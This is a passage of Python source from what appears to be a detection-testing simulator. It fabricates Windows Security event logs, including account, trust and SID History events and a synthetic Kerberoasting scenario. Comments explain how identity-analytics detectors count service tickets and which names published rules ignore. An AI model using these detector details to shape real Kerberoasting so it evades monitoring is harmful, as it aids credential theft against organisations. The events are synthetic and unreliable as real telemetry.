        f"Service Start Type:  {d.get('StartType','')}\r\n"
        f"Service Account:  {d.get('AccountName','')}"
    )


def _msg_4720(d):
    return (
        "A user account was created.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "New Account:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('TargetDomainName','')}\r\n\r\n"
        "Attributes:\r\n"
        f"\tSAM Account Name:\t{d.get('SamAccountName','')}\r\n"
        f"\tDisplay Name:\t\t{d.get('DisplayName','')}\r\n"
        f"\tUser Principal Name:\t{d.get('UserPrincipalName','')}\r\n"
        f"\tHome Directory:\t\t{d.get('HomeDirectory','')}\r\n"
        f"\tHome Drive:\t\t{d.get('HomePath','')}\r\n"
        f"\tScript Path:\t\t{d.get('ScriptPath','')}\r\n"
        f"\tProfile Path:\t\t{d.get('ProfilePath','')}\r\n"
        f"\tUser Workstations:\t{d.get('UserWorkstations','')}\r\n"
        f"\tPassword Last Set:\t{d.get('PasswordLastSet','')}\r\n"
        f"\tAccount Expires:\t\t{d.get('AccountExpires','')}\r\n"
        f"\tPrimary Group ID:\t{d.get('PrimaryGroupId','')}\r\n"
        f"\tAllowed To Delegate To:\t{d.get('AllowedToDelegateTo','')}\r\n"
        f"\tOld UAC Value:\t\t{d.get('OldUacValue','')}\r\n"
        f"\tNew UAC Value:\t\t{d.get('NewUacValue','')}\r\n"
        f"\tUser Account Control:\t{d.get('UserAccountControl','')}\r\n"
        f"\tUser Parameters:\t{d.get('UserParameters','')}\r\n"
        f"\tSID History:\t\t{d.get('SidHistory','')}\r\n"
        f"\tLogon Hours:\t\t{d.get('LogonHours','')}\r\n\r\n"
        "Additional Information:\r\n"
        f"\tPrivileges:\t\t{d.get('PrivilegeList','')}"
    )


def _msg_4722(d):
    return (
        "A user account was enabled.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Target Account:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('TargetDomainName','')}"
    )


def _msg_4724(d):
    return (
        "An attempt was made to reset an account's password.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Target Account:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('TargetDomainName','')}"
    )


def _msg_4725(d):
    return (
        "A user account was disabled.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Target Account:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('TargetDomainName','')}"
    )


def _msg_4726(d):
    return (
        "A user account was deleted.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Target Account:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('TargetDomainName','')}"
    )


def _msg_4738(d):
    return (
        "A user account was changed.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Target Account:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('TargetDomainName','')}\r\n\r\n"
        "Changed Attributes:\r\n"
        f"\tSAM Account Name:\t{d.get('SamAccountName','')}\r\n"
        f"\tDisplay Name:\t\t{d.get('DisplayName','')}\r\n"
        f"\tUser Principal Name:\t{d.get('UserPrincipalName','')}\r\n"
        f"\tHome Directory:\t\t{d.get('HomeDirectory','')}\r\n"
        f"\tHome Drive:\t\t{d.get('HomePath','')}\r\n"
        f"\tScript Path:\t\t{d.get('ScriptPath','')}\r\n"
        f"\tProfile Path:\t\t{d.get('ProfilePath','')}\r\n"
        f"\tUser Workstations:\t{d.get('UserWorkstations','')}\r\n"
        f"\tPassword Last Set:\t{d.get('PasswordLastSet','')}\r\n"
        f"\tAccount Expires:\t\t{d.get('AccountExpires','')}\r\n"
        f"\tPrimary Group ID:\t{d.get('PrimaryGroupId','')}\r\n"
        f"\tAllowed To Delegate To:\t{d.get('AllowedToDelegateTo','')}\r\n"
        f"\tOld UAC Value:\t\t{d.get('OldUacValue','')}\r\n"
        f"\tNew UAC Value:\t\t{d.get('NewUacValue','')}\r\n"
        f"\tUser Account Control:\r\n"
        f"\t\t{d.get('UserAccountControl','')}\r\n"
        f"\tUser Parameters:\t{d.get('UserParameters','')}\r\n"
        f"\tSID History:\t\t{d.get('SidHistory','')}\r\n"
        f"\tLogon Hours:\t\t{d.get('LogonHours','')}"
    )


def _msg_4706(d):
    return (
        "A new trust was created to a domain.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        f"\tDomain Name:\t\t{d.get('DomainName','')}\r\n"
        f"\tDomain ID:\t\t{d.get('DomainSid','')}\r\n"
        f"\tTrust Type:\t\t{d.get('TdoType','')}\r\n"
        f"\tTrust Direction:\t{d.get('TdoDirection','')}\r\n"
        f"\tTrust Attributes:\t{d.get('TdoAttributes','')}\r\n"
        f"\tSID Filtering:\t\t{d.get('SidFilteringEnabled','')}"
    )


def _msg_4716(d):
    return (
        "Trusted domain information was modified.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        f"\tDomain Name:\t\t{d.get('DomainName','')}\r\n"
        f"\tDomain ID:\t\t{d.get('DomainSid','')}\r\n"
        f"\tTrust Attributes:\t{d.get('TdoAttributes','')}\r\n"
        f"\tSID Filtering:\t\t{d.get('SidFilteringEnabled','')}"
    )


def _msg_4865(d):
    return (
        "A trusted forest information entry was added.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        f"\tForest Root:\t\t{d.get('ForestRootSid','')}\r\n"
        f"\tForest Root Domain:\t{d.get('ForestRoot','')}\r\n"
        f"\tOperation ID:\t\t{d.get('OperationId','')}\r\n"
        f"\tEntry Type:\t\t{d.get('EntryType','')}\r\n"
        f"\tFlags:\t\t\t{d.get('Flags','')}\r\n"
        f"\tTop Level Name:\t\t{d.get('TopLevelName','')}\r\n"
        f"\tDNS Name:\t\t{d.get('DnsName','')}\r\n"
        f"\tNetBIOS Name:\t\t{d.get('NetbiosName','')}"
    )


def _msg_4867(d):
    return _msg_4865(d).replace("was added", "was modified")


def _msg_4765(d):
    return (
        "SID History was added to an account.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Target Account:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('TargetDomainName','')}\r\n\r\n"
        "Source Account:\r\n"
        f"\tSecurity ID:\t\t{d.get('SourceSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SourceUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SourceDomainName','')}"
    )


def _msg_4766(d):
    return _msg_4765(d).replace(
        "SID History was added to an account.",
        "An attempt to add SID History to an account failed.")


def _msg_4928(d):
    return (
        "An Active Directory replica source naming context was established.\r\n\r\n"
        f"\tDestination DRA:\t{d.get('DestinationDRA','')}\r\n"
        f"\tSource DRA:\t\t{d.get('SourceDRA','')}\r\n"
        f"\tSource Address:\t\t{d.get('SourceAddr','')}\r\n"
        f"\tNaming Context:\t\t{d.get('NamingContext','')}\r\n"
        f"\tOptions:\t\t{d.get('Options','')}\r\n"
        f"\tSession ID:\t\t{d.get('SessionID','')}"
    )


def _msg_4929(d):
    return _msg_4928(d).replace("was established", "was removed")


_MSG_BUILDERS = {
    4624: _msg_4624,
    4625: _msg_4625,
    4634: _msg_4634,
    4647: _msg_4647,
    4648: _msg_4648,
    4672: _msg_4672,
    4688: _msg_4688,
    4689: _msg_4689,
    4740: _msg_4740,
    4767: _msg_4767,
    4768: _msg_4768,
    4769: _msg_4769,
    4771: _msg_4771,
    4776: _msg_4776,
    4662: _msg_4662,
    4656: _msg_4656,
    4663: _msg_4663,
    4728: _msg_4728,
    4732: _msg_4732,
    4741: _msg_4741,
    4742: _msg_4742,
    4781: _msg_4781,
    4756: _msg_4756,
    4729: _msg_4729,
    4733: _msg_4733,
    4757: _msg_4757,
    5136: _msg_5136,
    5137: _msg_5137,
    4886: _msg_4886,
    4887: _msg_4887,
    4888: _msg_4888,
    4898: _msg_4898,
    4899: _msg_4899,
    4900: _msg_4900,
    4720: _msg_4720,
    4697: _msg_4697,
    1102: _msg_1102,
    4706: _msg_4706,
    4716: _msg_4716,
    4865: _msg_4865,
    4867: _msg_4867,
    4765: _msg_4765,
    4766: _msg_4766,
    4928: _msg_4928,
    4929: _msg_4929,
    4698: _msg_4698,
    4699: _msg_4699,
    5140: _msg_5140,
    5145: _msg_5145,
    4722: _msg_4722,
    4724: _msg_4724,
    4725: _msg_4725,
    4726: _msg_4726,
    4738: _msg_4738,
    1644: _msg_1644,
}

# 4625 Status/SubStatus → FailureReason mapping.  Status is the primary
# failure code; SubStatus provides additional detail.  The %%xxxx codes are
# Windows parameter insertion strings rendered by Event Viewer.
# (status, sub_status, failure_reason_%%_code)
_FAILURE_REASONS = [
    ("0xC000006D", "0xC000006A", "%%2313"),  # Unknown user name or bad password (bad pw)
    ("0xC000006D", "0xC0000064", "%%2313"),  # Unknown user name or bad password (no user)
    ("0xC000006E", "0xC000006F", "%%2311"),  # Account logon time restriction violation
    ("0xC000006E", "0xC0000070", "%%2312"),  # User not allowed to logon at this computer
    ("0xC000006E", "0xC0000071", "%%2309"),  # Password has expired
    ("0xC000006E", "0xC0000072", "%%2310"),  # Account currently disabled
    ("0xC0000193", "0x0",        "%%2305"),  # Account has expired
    ("0xC0000224", "0x0",        "%%2308"),  # User must change password at next logon
    ("0xC0000234", "0x0",        "%%2307"),  # Account locked out
    ("0xC0000413", "0xC0000413", "%%2304"),  # Authentication firewall refused connection
]

# Kerberos 4771/4768 failure codes (RFC 4120 error numbers, Windows formats
# them as hex).
_KRB_FAILURE_CODES = [
    ("0x6",  "Client not found in Kerberos database"),
    ("0x12", "Client's credentials have been revoked"),
    ("0x17", "Password has expired"),
    ("0x18", "Pre-authentication information was invalid"),
    ("0x25", "Clock skew too great"),
]

# Kerberos TicketEncryptionType values
# 0x01 DES-CBC-CRC     (deprecated/weak)
# 0x03 DES-CBC-MD5     (deprecated/weak)
# 0x11 AES128-CTS-HMAC-SHA1-96
# 0x12 AES256-CTS-HMAC-SHA1-96
# 0x17 RC4-HMAC        (used in Kerberoasting)
# 0x18 RC4-HMAC-EXP    (weak)
_TICKET_ENC_NORMAL = ["0x12", "0x12", "0x12", "0x11", "0x12"]   # almost always AES
_TICKET_ENC_WEAK   = ["0x17", "0x18", "0x01", "0x03"]          # RC4 / DES

# NTLM auth package — Windows always emits this literal string for 4776
_NTLM_PACKAGE = "MICROSOFT_AUTHENTICATION_PACKAGE_V1_0"

# Kerberos authentication package names used in 4624
_KRB_PACKAGE  = "Kerberos"
_NEG_PACKAGE  = "Negotiate"
_NTLM_PACKAGE_SHORT = "NTLM"

# Common local/system SIDs
_SID_SYSTEM       = "S-1-5-18"
_SID_LOCAL_SERVICE= "S-1-5-19"
_SID_NETWORK_SVC  = "S-1-5-20"
_SID_ANON         = "S-1-0-0"

# Domain RID counter base – synthetic but realistic-looking domain SID prefix
_SYNTH_DOMAIN_SID = "S-1-5-21-3457937927-2839227994-823803824"

# Process names/paths keyed by logon type category.
# Windows uses specific processes for each logon scenario.
# The Security channel is written by LSASS, so its PID is what appears in
# <Execution ProcessID> on every record, and in EventData ProcessId whenever the
# logon-requesting process is LSASS itself. Pinned here so the two never
# disagree, and so one PID never names two different executables (0x248
# previously meant lsass.exe on the DC path and svchost.exe in this table).
_LSASS_PID_HEX = "0x248"
_LSASS_PID_DEC = str(int(_LSASS_PID_HEX, 16))     # 584


def _lsass_pid(computer):
    """LSASS's PID on this host, as (hex, decimal).

    One PID per host for the life of its boot -- that part of the original pinning
    was right -- but it was pinned GLOBALLY, so all 500+ hosts in the estate reported
    lsass at 584 across every one of ~25,000 Security events. A real fleet has a
    different PID per machine, assigned at boot, and anything reasoning about process
    identity saw a single value.

    Derived from the computer name so it is stable for that host across restarts, the
    same guarantee the global constant gave. Windows hands out PIDs in multiples of
    four, and lsass starts early, so the realistic range is a few hundred to ~1500.
    """
    if not computer:
        return _LSASS_PID_HEX, _LSASS_PID_DEC
    digest = hashlib.sha256(f"lsass:{str(computer).lower()}".encode()).digest()
    pid = 500 + (int.from_bytes(digest[:4], "big") % 250) * 4     # 500..1496, x4
    return hex(pid), str(pid)

_LOGON_PROCESSES_BY_TYPE = {
    "interactive": [("0x1d4", "C:\\Windows\\System32\\winlogon.exe"),
                    ("0xb44", "C:\\Windows\\System32\\svchost.exe")],
    "service":     [("0x2f8", "C:\\Windows\\System32\\svchost.exe"),
                    ("0x5f4", "C:\\Windows\\System32\\services.exe")],
    "network":     [(_LSASS_PID_HEX, "C:\\Windows\\System32\\lsass.exe")],
    "unlock":      [("0x1d4", "C:\\Windows\\System32\\winlogon.exe")],
    "remote":      [("0x1d4", "C:\\Windows\\System32\\winlogon.exe")],
    "cached":      [("0x1d4", "C:\\Windows\\System32\\winlogon.exe")],
}
_LOGON_PROCESSES_DEFAULT = [(_LSASS_PID_HEX, "C:\\Windows\\System32\\lsass.exe")]

# LogonProcessName values Windows emits for various scenarios
_LOGON_PROCESS_NAMES = {
    "interactive":        ["User32 ", "Advapi  "],
    "network":            ["NtLmSsp ", "Kerberos"],
    "remote":             ["User32 ", "Advapi  "],
    "cached":             ["Advapi  "],
    "service":            ["Advapi  "],
    "unlock":             ["User32 "],
}

# Known service account and computer account name patterns
_SERVICE_ACCOUNT_SPNS = [
    "MSSQLSvc/sql01.examplecorp.local:1433",
    "MSSQLSvc/sql02.examplecorp.local:1433",
    "MSSQLSvc/sql03.examplecorp.local:1433",
    "MSSQLSvc/reportserver.examplecorp.local",
    "MSSQLSvc/crmdb.examplecorp.local:1433",
    "MSSQLSvc/datawarehouse.examplecorp.local:1433",
    "HTTP/intranet.examplecorp.local",
    "HTTP/sharepoint.examplecorp.local",
    "HTTP/jenkins.examplecorp.local",
    "HTTP/confluence.examplecorp.local",
    "HTTP/jira.examplecorp.local",
    "HTTP/gitlab.examplecorp.local",
    "HTTP/exchange.examplecorp.local",
    "LDAP/dc01.examplecorp.local",
    "LDAP/dc02.examplecorp.local",
    "cifs/fs01.examplecorp.local",
    "cifs/fs02.examplecorp.local",
    "cifs/backup01.examplecorp.local",
    "TERMSRV/rdp-gw01.examplecorp.local",
    "TERMSRV/rdp-gw02.examplecorp.local",
    "WSMAN/mgmt01.examplecorp.local",
    "exchangeMDB/exchange01.examplecorp.local",
    "SAPService/sap01.examplecorp.local",
]

_SERVICE_ACCOUNT_SAMS = [
    "svc_sql_prod",   "svc_sql_dev",   "svc_iis",   "svc_sharepoint",
    "svc_backup",     "svc_monitoring","svc_jenkins","svc_reporting",
    "svc_crm",        "svc_etl",
]

_SPN_TO_SERVICE_ACCOUNT = {
    "MSSQLSvc/sql01.examplecorp.local:1433":      "svc_sql_prod",
    "MSSQLSvc/sql02.examplecorp.local:1433":      "svc_sql_dev",
    "MSSQLSvc/sql03.examplecorp.local:1433":      "svc_sql_prod",
    "MSSQLSvc/reportserver.examplecorp.local":     "svc_reporting",
    "MSSQLSvc/crmdb.examplecorp.local:1433":       "svc_crm",
    "MSSQLSvc/datawarehouse.examplecorp.local:1433":"svc_etl",
    "HTTP/intranet.examplecorp.local":             "svc_iis",
    "HTTP/sharepoint.examplecorp.local":           "svc_sharepoint",
    "HTTP/jenkins.examplecorp.local":              "svc_jenkins",
    "HTTP/confluence.examplecorp.local":           "svc_iis",
    "HTTP/jira.examplecorp.local":                 "svc_iis",
    "HTTP/gitlab.examplecorp.local":               "svc_iis",
    "HTTP/exchange.examplecorp.local":             "svc_iis",
    "exchangeMDB/exchange01.examplecorp.local":    "svc_iis",
    "SAPService/sap01.examplecorp.local":          "svc_crm",
    "WSMAN/mgmt01.examplecorp.local":              "svc_monitoring",
}


# Kerberoastable SPN inventory used by the volume-based Kerberoasting generator.
# Two properties matter to the XSIAM Identity Analytics detectors
# ("A user requested multiple service tickets" / "A user received multiple weakly
# encrypted service tickets"), both of which count DISTINCT services associated
# with *user* accounts per requesting user:
#   1. every SPN maps 1:1 to its own service account, so N tickets == N distinct
#      ServiceName values (the benign _SERVICE_ACCOUNT_SPNS pool is many-to-one
#      and collapses 23 SPNs down to 9 accounts);
#   2. no entry resolves to a computer account — every published 4769
#      Kerberoasting rule discards ServiceName values ending in "$".
_KERBEROAST_SERVICE_ACCOUNTS = [
    ("svc_mssql_fin",     "MSSQLSvc/fin-sql01.examplecorp.local:1433"),
    ("svc_mssql_hr",      "MSSQLSvc/hr-sql01.examplecorp.local:1433"),
    ("svc_mssql_crm",     "MSSQLSvc/crm-sql01.examplecorp.local:1433"),
    ("svc_mssql_erp",     "MSSQLSvc/erp-sql01.examplecorp.local:1433"),
    ("svc_mssql_dw",      "MSSQLSvc/dw-sql01.examplecorp.local:1433"),
    ("svc_mssql_rpt",     "MSSQLSvc/rpt-sql01.examplecorp.local:1433"),
    ("svc_mssql_dev",     "MSSQLSvc/dev-sql01.examplecorp.local:1433"),
    ("svc_mssql_qa",      "MSSQLSvc/qa-sql01.examplecorp.local:1433"),
    ("svc_mssql_stage",   "MSSQLSvc/stg-sql01.examplecorp.local:1433"),
    ("svc_mssql_arch",    "MSSQLSvc/arch-sql01.examplecorp.local:1433"),
    ("svc_oracle_fin",    "oracle/fin-ora01.examplecorp.local:1521"),
    ("svc_oracle_erp",    "oracle/erp-ora01.examplecorp.local:1521"),
    ("svc_postgres_app",  "postgres/app-pg01.examplecorp.local:5432"),
    ("svc_iis_intranet",  "HTTP/intranet-app.examplecorp.local"),
    ("svc_iis_portal",    "HTTP/portal.examplecorp.local"),
    ("svc_iis_extranet",  "HTTP/extranet.examplecorp.local"),
    ("svc_sp_prod",       "HTTP/sp-prod.examplecorp.local"),
    ("svc_sp_dr",         "HTTP/sp-dr.examplecorp.local"),
    ("svc_jenkins_build", "HTTP/jenkins-build.examplecorp.local"),
    ("svc_jenkins_deploy","HTTP/jenkins-deploy.examplecorp.local"),
    ("svc_gitlab_web",    "HTTP/gitlab-web.examplecorp.local"),
    ("svc_gitlab_runner", "HTTP/gitlab-runner.examplecorp.local"),
    ("svc_confluence",    "HTTP/confluence-app.examplecorp.local"),
    ("svc_jira",          "HTTP/jira-app.examplecorp.local"),
    ("svc_bamboo",        "HTTP/bamboo.examplecorp.local"),
    ("svc_nexus",         "HTTP/nexus.examplecorp.local"),
    ("svc_artifactory",   "HTTP/artifactory.examplecorp.local"),
    ("svc_grafana",       "HTTP/grafana.examplecorp.local"),
    ("svc_kibana",        "HTTP/kibana.examplecorp.local"),
    ("svc_splunk_web",    "HTTP/splunk-web.examplecorp.local"),
    ("svc_tableau",       "HTTP/tableau.examplecorp.local"),
    ("svc_powerbi_gw",    "HTTP/pbi-gateway.examplecorp.local"),
    ("svc_adfs_farm",     "HTTP/adfs-farm.examplecorp.local"),
    ("svc_wsus",          "HTTP/wsus.examplecorp.local"),
    ("svc_sccm_mp",       "HTTP/sccm-mp.examplecorp.local"),
    ("svc_vcenter",       "HTTP/vcenter.examplecorp.local"),
    ("svc_netapp_mgmt",   "HTTP/netapp-mgmt.examplecorp.local"),
    ("svc_nessus_scan",   "HTTP/nessus.examplecorp.local"),
    ("svc_exchange_ews",  "HTTP/ews.examplecorp.local"),
    ("svc_exchange_owa",  "HTTP/owa.examplecorp.local"),
    ("svc_exchange_ab",   "exchangeAB/exch-ab01.examplecorp.local"),
    ("svc_exchange_rfr",  "exchangeRFR/exch-rfr01.examplecorp.local"),
    ("svc_exchange_mdb",  "exchangeMDB/exch-mdb01.examplecorp.local"),
    ("svc_sap_prod",      "SAPService/sap-prod01.examplecorp.local"),
    ("svc_sap_dev",       "SAPService/sap-dev01.examplecorp.local"),
    ("svc_termsrv_farm",  "TERMSRV/rds-farm01.examplecorp.local"),
    ("svc_termsrv_gw",    "TERMSRV/rds-gw01.examplecorp.local"),
    ("svc_wsman_mgmt",    "WSMAN/wsman-mgmt01.examplecorp.local"),
    ("svc_wsman_auto",    "WSMAN/wsman-auto01.examplecorp.local"),
    ("svc_ftp_edi",       "ftp/edi-ftp01.examplecorp.local"),
    ("svc_smtp_relay",    "SMTP/smtp-relay01.examplecorp.local"),
    ("svc_ldap_proxy",    "ldap/ldap-proxy01.examplecorp.local"),
    ("svc_kafka",         "kafka/kafka01.examplecorp.local:9092"),
    ("svc_mongodb",       "mongodb/mongo01.examplecorp.local:27017"),
    ("svc_rabbitmq",      "amqp/mq01.examplecorp.local:5672"),
    ("svc_veeam_backup",  "VeeamBackupSvc/veeam01.examplecorp.local"),
]

_KERBEROAST_SPNS = [spn for _acct, spn in _KERBEROAST_SERVICE_ACCOUNTS]

# Register the 1:1 mapping so _build_4769 resolves ServiceName for these SPNs
# without polluting the benign _SERVICE_ACCOUNT_SPNS pool used by normal traffic.
_SPN_TO_SERVICE_ACCOUNT.update(
    {spn: acct for acct, spn in _KERBEROAST_SERVICE_ACCOUNTS})


# Per-process mutable state

# _OPEN_SESSIONS:  hostname → list of open session dicts
#   { "logon_id":"0x...", "target_user_sid":"...", "target_user_name":"...",
#     "target_domain":"...", "logon_type":2, "ip":"10.0.0.5",
#     "workstation":"WKSX", "start":<epoch seconds>,
#     "auth_package":"Kerberos" }
_OPEN_SESSIONS: dict[str, list] = {}

# _FAIL_COUNTS:  username → count of consecutive 4625/4771 failures since
# the last success.  Used to time lockouts.
_FAIL_COUNTS: dict[str, int] = {}

# Monotonically increasing RecordNumber counters, per source host.
_RECORD_NUMBERS: dict[str, int] = {}

# Stable user SIDs derived from the username so the same user always gets the
# same SID across events/restarts (mirrors how real AD assigns RIDs).
_USER_SIDS: dict[str, str] = {}

# Thread safety: the simulator runs modules in parallel threads.
_STATE_LOCK = threading.Lock()

# --- Parallel host mode infrastructure ---
_output_queue: _queue_mod.Queue = _queue_mod.Queue(maxsize=1000)
_status_queue: _queue_mod.Queue = _queue_mod.Queue(maxsize=200)
# Threats travel apart from benign traffic. They used to share _output_queue with ~266
# benign workers that kept it permanently full, so a threat's put() timed out part-way:
# the rest of that threat was lost and -- its fire time already advanced -- never
# retried. Measured 2026-10-06 over 3.5 days: 8.16M Windows events dropped, and Windows
# fired 20 threats while every other module fired 42. Each entry here is ONE whole
# threat, (name, items), and generate_log() drains this queue before benign traffic.
_threat_queue: _queue_mod.Queue = _queue_mod.Queue(maxsize=100)


def _put_backpressured(q, item, stop_event):
    """Wait for room instead of dropping. The drain in generate_log() is the real rate
    limit (50 events per call, one call per second), so a full queue means "generate
    slower", not "throw events away": workers block here and generation settles at
    what can actually be delivered. Returns False only when the simulator is stopping."""
    while not stop_event.is_set():
        try:
            q.put(item, timeout=1.0)
            return True
        except _queue_mod.Full:
            continue
    return False
_worker_stats: dict = {}
_orchestrator_started = False
_orchestrator_lock = threading.Lock()
_workers_stop = threading.Event()


# ── Time-ordered release: record ids follow time ─────────────────────────────────────
# A real host assigns EventRecordID when it writes the event, so per channel the ids
# rise with time. The workers used to build a whole sequence at once (ids taken then)
# and ship it immediately, with timestamps spread over seconds to minutes -- so ~16%
# of a host's consecutive ids ran backwards in time. Workers now build events with a
# placeholder id and SCHEDULE them; one release thread hands each event out when its
# timestamp arrives and assigns the real id at that moment. A sequence that would
# start in the past is shifted to start now (gaps kept), so nothing is released out
# of time order and nothing is ever stamped in the future.
#
# Only the worker threads defer. Scenario events, the harness and other direct callers
# of the generator tables run on other threads and stay immediate (ids at build).
_DEFER_IDS = threading.local()          # .on is True only inside worker threads
_RID_PENDING = "@rid:"                  # placeholder record_id, "@rid:<counter key>"
_release_heap: list = []                # (ts, seq, threat_group|None, threat_name, record)
_release_cond = threading.Condition()
_release_seq = itertools.count()
_RELEASE_MAX_PENDING = 200_000          # schedulers wait above this (memory bound)
_PUBLISH_KEY = "@publish"               # heap entry that publishes a logon to the activity bus
# Events handed to the queues per releaser pass. Unbounded, the first pass after start
# took every due event (thousands) before delivering any; with the dashboard's other
# modules saturating the GIL that pass ran for minutes and Windows delivered nothing.
_RELEASE_CHUNK = 2000


def _deferring() -> bool:
    return getattr(_DEFER_IDS, "on", False)


def _schedule(items, stop_event, threat_name=None) -> bool:
    """Queue one generator result for release at its own timestamps. A threat's
    events share a group, so only its first released chunk carries its name (the
    dashboard counts one threat per labelled chunk). False only when stopping."""
    publishes = getattr(_DEFER_IDS, "publish", None) or []
    _DEFER_IDS.publish = None
    recs = [json.loads(i) if isinstance(i, str) else i for i in items if i]
    if not recs:
        for u in publishes:
            _publish_now(u)
        return True
    times = [_parse_iso_ts(r["time_created"]) for r in recs]
    shift = max(0.0, time.time() - min(times))       # never start in the past
    group = next(_release_seq) if threat_name else None
    with _release_cond:
        while len(_release_heap) >= _RELEASE_MAX_PENDING and not stop_event.is_set():
            _release_cond.wait(timeout=1.0)
        if stop_event.is_set():
            return False
        for r, t in zip(recs, times):
            if shift:
                r["time_created"] = _iso_ts(t + shift)
            heapq.heappush(_release_heap, (t + shift, next(_release_seq), group, threat_name, r))
        # Session starts go out with the result's last event (see _publish_logon).
        end = max(times) + shift
        for u in publishes:
            heapq.heappush(_release_heap, (end, next(_release_seq), None, None, {_PUBLISH_KEY: u}))
        _release_cond.notify_all()
    return True


def _releaser(stop_event):
    """Single release thread: pops events whose time has come, in time order, assigns
    their record ids, and feeds the queues generate_log() drains."""
    labelled = set()
    while not stop_event.is_set():
        with _release_cond:
            now = time.time()
            due = []
            while (_release_heap and _release_heap[0][0] <= now
                   and len(due) < _RELEASE_CHUNK):
                due.append(heapq.heappop(_release_heap))
            if not due:
                wait = (_release_heap[0][0] - now) if _release_heap else 1.0
                _release_cond.wait(timeout=min(1.0, max(0.01, wait)))
                continue
            _release_cond.notify_all()                   # room for waiting schedulers
        _reserve_missing_blocks({str(r.get("record_id", ""))[len(_RID_PENDING):]
                                 for _t, _s, _g, _n, r in due
                                 if str(r.get("record_id", "")).startswith(_RID_PENDING)})
        benign, threats = [], {}
        for _ts, _seq, group, name, r in due:            # release order == time order
            if _PUBLISH_KEY in r:
                _publish_now(r[_PUBLISH_KEY], ts=_ts)
                continue
            rid = str(r.get("record_id", ""))
            if rid.startswith(_RID_PENDING):
                r["record_id"] = str(_next_record_number(rid[len(_RID_PENDING):]))
            line = json.dumps(r)
            if group is not None and group not in labelled:
                threats.setdefault(group, (name, []))[1].append(line)
            else:
                benign.append(line)
